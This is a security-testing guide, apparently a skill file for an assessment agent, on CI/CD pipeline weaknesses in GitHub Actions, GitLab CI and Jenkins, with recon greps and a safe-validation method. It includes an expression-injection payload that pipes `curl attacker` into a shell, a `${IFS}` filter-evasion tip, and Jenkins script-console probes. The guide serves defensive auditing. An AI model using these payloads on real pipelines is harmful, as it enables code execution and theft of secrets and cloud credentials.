---
name: ci-cd-pipelines
description: CI/CD pipeline security for GitHub Actions, GitLab CI, and Jenkins covering pull_request_target and workflow_run abuse, expression injection, token and secret exposure, self-hosted runners, OIDC trust policies, and unpinned dependencies
---

# CI/CD Pipelines

A pipeline runs code with secrets, write tokens, and cloud credentials. The core question for every job is: **can untrusted input (a fork PR, an issue title, a branch name, an artifact) reach code execution or an expression in a context that holds privileges?** Most findings come from reading workflow files in the repository; confirm exploitability without triggering real deployments.

## Attack Surface

- GitHub Actions: `.github/workflows/*.yml`, composite actions in `.github/actions/`, reusable workflows
- GitLab CI: `.gitlab-ci.yml`, included templates, `rules:` and `only/except`
- Jenkins: `Jenkinsfile`, shared libraries, exposed Jenkins UI and script console
- Other: CircleCI (`.circleci/config.yml`), Azure Pipelines (`azure-pipelines.yml`), Buildkite, Drone
- Deployment trust: cloud OIDC roles trusting the CI provider, registry and package-publish credentials
- Build inputs: dependency lockfiles, caches, artifacts, container base images

## Reconnaissance

```bash
# Inventory triggers and privileged contexts
grep -rnE "pull_request_target|workflow_run|issue_comment|issues:|discussion|fork|self-hosted" .github/workflows
# Expressions that interpolate attacker-controlled event fields into run steps
grep -rnE '\$\{\{\s*github\.(event\.(issue|pull_request|comment|review|discussion|head_commit|commits|pages)|head_ref)' .github
# Token permissions and secret usage
grep -rnE "permissions:|secrets\.|GITHUB_TOKEN|id-token:" .github/workflows
# Unpinned third-party actions (tag or branch instead of a full commit SHA)
grep -rnE "uses: [^./][^@]+@(v?[0-9]+(\.[0-9]+)*|main|master)\s*$" .github
```

If available or installable in the sandbox, run a dedicated linter for a second opinion: `pip install zizmor && zizmor .github/workflows` or `actionlint`. Treat their output as leads to verify, not findings.

## Key Vulnerabilities

### `pull_request_target` with Checkout of PR Code ("pwn request")
- `pull_request_target` runs in the base repo context with secrets and a write-capable token
- Vulnerable when the job checks out the PR head (`ref: ${{ github.event.pull_request.head.sha }}` or `head.ref`) and then executes anything from it: `npm install` (lifecycle scripts), `make`, test runners, build scripts, local actions
- A label gate (`if: contains(labels, 'safe')`) is a mitigation only if labeling requires maintainer review and the code cannot change after labeling (TOCTOU between label and checkout)

### Expression (Script) Injection
- `${{ }}` is expanded before the shell runs. `run: echo "${{ github.event.issue.title }}"` with title `"; curl attacker | sh; #` executes code
- Attacker-controlled fields: issue/PR title and body, comment body, review body, branch name (`github.head_ref`), commit messages, author names and emails, page names
- Also dangerous inside `actions/github-script` `script:` blocks and in `with:` inputs that a composite action passes to `run:`
- Safe pattern: pass through `env:` and quote the shell variable: `env: TITLE: ${{ github.event.issue.title }}` → `run: echo "$TITLE"`

### `workflow_run` and Artifact Poisoning
- A privileged `workflow_run` workflow downloads artifacts produced by an unprivileged PR workflow and executes or trusts them (extracting over the workspace, sourcing scripts, reading `pr_number` files into expressions)
- Artifacts from fork PRs are attacker-controlled; check how they are extracted (path traversal on unzip) and used

### Excessive Token Permissions
- No top-level `permissions:` block → token defaults depend on repo or org settings (older repos often grant write-all)
- `contents: write`, `packages: write`, `id-token: write`, or `actions: write` on jobs that process untrusted input
- `persist-credentials` (default true in `actions/checkout`) leaves the token in `.git/config` for later steps and artifacts

### Self-Hosted Runners on Public Repos
- Fork PRs can run on self-hosted runners unless approval is required; non-ephemeral runners keep state, credentials, and network access to internal systems between jobs
- Look for `runs-on: self-hosted` (or custom labels) in workflows reachable by `pull_request` from forks

### Secrets Exposure
- Secrets echoed or written to artifacts, caches, or job summaries; masking fails for transformed values (base64, JSON fragments, multi-line)
- `secrets: inherit` into reusable workflows that do not need them
- Secrets available to steps that run third-party or PR-controlled code

### OIDC Trust Policy Misconfiguration
- Cloud roles trusting `token.actions.githubusercontent.com` must pin `sub` to a repo and ref or environment. Wildcards such as `repo:org/*` or missing `sub` conditions let any repo (or any branch/PR) assume the role
- Check AWS IAM trust policies, GCP Workload Identity provider conditions, and Azure federated credentials (load `cloud/aws`, `cloud/gcp`, `cloud/azure`)

### Unpinned and Mutable Dependencies
- Third-party actions referenced by tag or branch can be repointed by their owner or a compromised maintainer; pin to full commit SHAs
- `curl | sh` installers, `latest` container tags, and unlocked package installs in build steps
- Cache poisoning: an unprivileged workflow writes a cache key that a privileged workflow later restores

### GitLab CI Specifics
- Protected variables exposed to unprotected branches or merge-request pipelines from forks
- `CI_JOB_TOKEN` scope too broad (access to other projects)
- `include:` of remote templates from mutable URLs or other projects without a pinned `ref`
- Shared runners with Docker-in-Docker and `privileged = true`

### Jenkins Specifics
- Unauthenticated or weakly authenticated UI; `/script` Groovy console = RCE
- Multibranch pipelines building fork PRs with the `Jenkinsfile` from the PR (trusted-only setting disabled)
- Credentials bound into steps that run PR code; `withCredentials` output leaking to the console log
- Black-box checks: `/whoAmI`, `/asynchPeople/`, `/script`, `/computer/` and version headers (`X-Jenkins`)

## Testing Methodology

1. **Inventory workflows** and classify each trigger as trusted (push to protected branch, maintainer-only dispatch) or untrusted (fork PR, issues, comments, `workflow_run` from PR workflows)
2. **Trace untrusted input** to `run:`, `script:`, checkout refs, artifact consumption, and cache restore
3. **Map privileges** per job: token permissions, secrets referenced, OIDC, self-hosted runners, environments with protection rules
4. **Flag the intersection** of untrusted input and privileges; those are the candidate findings
5. **Confirm safely:** prove the injection or code path with a harmless marker (for example, write a string to the job log), in a fork or test repo you control, never against the production repository without explicit authorization
6. **Review cloud trust** for OIDC roles and their `sub`/`aud` conditions
7. **Check pinning** of actions, images, and installers

## Validation

1. Show the exact workflow file, trigger, and step where untrusted input reaches execution or an expression, with the privileges available at that step
2. For pwn requests and injections, demonstrate execution with a harmless payload in an authorized test environment, or give a precise, reproducible trace from event field to shell when live testing is not authorized
3. For OIDC, show the trust policy condition and an example `sub` claim from an untrusted context that would satisfy it
4. For secret exposure, show where the secret value (or a reversible transform) appears in logs, artifacts, or caches

## False Positives

- `pull_request_target` that checks out only the base ref and never executes PR content
- `${{ }}` expressions in `if:` conditions or `with:` inputs that are not passed to a shell
- Fork PR workflows that run with read-only tokens and no secrets (GitHub's default for `pull_request` from forks)
- First-party actions (`actions/*`, `github/*`) pinned to a major tag in repositories that accept that risk; report as hardening, not a vulnerability
- Self-hosted runners on private repositories without fork PR access

## Impact

- Code execution with repository write access: push malicious commits, tamper with releases, poison packages
- Theft of deployment secrets, registry tokens, and cloud credentials
- Cloud account access via misconfigured OIDC trust
- Lateral movement into internal networks through self-hosted runners

## Pro Tips

1. Start with `pull_request_target`, `workflow_run`, and `issue_comment` workflows: they are where untrusted input meets privileges
2. Composite actions and reusable workflows hide `run:` steps; follow every `uses:` with a local path
3. Branch names may contain shell metacharacters such as `$(...)`, `;`, and backticks; spaces are not allowed, but `${IFS}` works as a substitute
4. Check job-level `permissions:` overrides; a restrictive top-level block can be widened per job
5. Severity follows privileges at the vulnerable step: write token + secrets + OIDC outranks a read-only token

## Summary

Pipeline compromise happens where untrusted triggers meet privileged context. Inventory triggers, trace attacker-controlled fields into execution, map the privileges at that point, and prove the path safely in an environment you are authorized to test.
